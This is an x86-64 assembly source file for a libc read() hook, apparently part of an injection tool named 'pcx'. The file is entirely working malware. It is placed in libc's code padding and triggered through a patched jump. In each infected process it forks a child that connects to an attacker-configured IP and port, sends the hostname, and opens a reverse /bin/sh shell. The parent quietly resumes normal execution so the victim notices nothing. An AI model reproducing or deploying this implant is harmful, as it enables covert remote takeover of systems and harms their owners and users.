/*
 * hook.S -- position-independent read() prologue hook for pcx
 *
 * Placed in the executable padding ("text cave") at the tail of libc's
 * RX PT_LOAD.  Invoked from a 5-byte E9 jump written over read()'s
 * prologue.  Fields marked with 32/16-bit sentinel constants are patched
 * by pcx.c at install time:
 *
 *   0xA1B2C3D4  disp32 -> libc RW-segment slack (per-process gate dword)
 *   0xB1C2D3E4  disp32 -> same gate dword (store 1)
 *   0xC1D2E3F4  disp32 -> __libc_single_threaded (cmpb prologue emulation)
 *   0xD1E2F3A4  disp32 -> read()+N (resume original code)
 *   0x12345678  dword  -> attacker IPv4 in network byte order (as LE imm)
 *   0xA55A      word   -> attacker TCP port in network byte order
 *
 * Behaviour:
 *   gate == 0  -> set gate, fork(); child connects back and execs /bin/sh;
 *                 parent restores registers and emulates the displaced
 *                 read() prologue, then jumps to read()+N.
 *   gate != 0  -> emulate prologue, jump to read()+N.
 */
.intel_syntax noprefix
.text
.global _start
_start:
    /* cmp dword ptr [rip + gate], GEN  (GEN is patched per injection so
       re-injection re-triggers processes that tripped an older hook) */
    .byte 0x81, 0x3d
    .long 0xA1B2C3D4
    .long 0x13579BDF
    je fast_path

    /* mov dword ptr [rip + gate], GEN */
    .byte 0xc7, 0x05
    .long 0xB1C2D3E4
    .long 0x13579BDF

    /* save caller registers used by read()'s continuation and scratch */
    push rdi
    push rsi
    push rdx
    push rcx
    push r8
    push r9
    push r10
    push r11
    push rax

    /* fork() */
    mov eax, 57
    syscall
    test eax, eax
    jz child

    pop rax
    pop r11
    pop r10
    pop r9
    pop r8
    pop rcx
    pop rdx
    pop rsi
    pop rdi
    jmp fast_path

child:
    add rsp, 72                 /* drop saved-register frame */

    /* socket(AF_INET, SOCK_STREAM, 0) */
    mov eax, 41
    mov edi, 2
    mov esi, 1
    xor edx, edx
    syscall
    test eax, eax
    js exit_child
    mov r12d, eax

    /* alarm(3): bound a blocking connect() */
    mov eax, 37
    mov edi, 3
    syscall

    /* connect(fd, {AF_INET, port, ip}, 16) */
    sub rsp, 16
    mov word ptr [rsp], 2
    mov word ptr [rsp + 2], 0xA55A
    mov dword ptr [rsp + 4], 0x12345678
    mov qword ptr [rsp + 8], 0
    mov eax, 42
    mov edi, r12d
    mov rsi, rsp
    mov edx, 16
    syscall
    test eax, eax
    jnz exit_child

    /* alarm(0): cancel the connect timeout now that we are connected */
    mov eax, 37
    xor edi, edi
    syscall

    /* uname(buf); write(fd, nodename, 65) */
    sub rsp, 400
    mov eax, 63
    mov rdi, rsp
    syscall
    mov eax, 1
    mov edi, r12d
    lea rsi, [rsp + 65]
    mov edx, 65
    syscall

    /* dup2(fd, 0/1/2) */
    mov eax, 33
    mov edi, r12d
    xor esi, esi
    syscall
    mov eax, 33
    mov edi, r12d
    mov esi, 1
    syscall
    mov eax, 33
    mov edi, r12d
    mov esi, 2
    syscall

    /* close_range(3, ~0, 0) */
    mov eax, 436
    mov edi, 3
    mov esi, 0xffffffff
    xor edx, edx
    syscall

    /* execve("/bin/sh", ["/bin/sh", NULL], NULL) */
    xor edx, edx
    push rdx
    movabs rbx, 0x0068732f6e69622f
    push rbx
    mov rdi, rsp
    push rdx
    push rdi
    mov rsi, rsp
    mov eax, 59
    syscall

exit_child:
    mov eax, 231                /* exit_group(0) */
    xor edi, edi
    syscall

fast_path:
    /* 20-byte prologue emulation slot (builder fills per prologue kind) */
    .byte 0x80, 0x3d
    .long 0xC1D2E3F4
    .byte 0x00
    .fill 33, 1, 0x90
    .byte 0xE9
    .long 0xD1E2F3A4
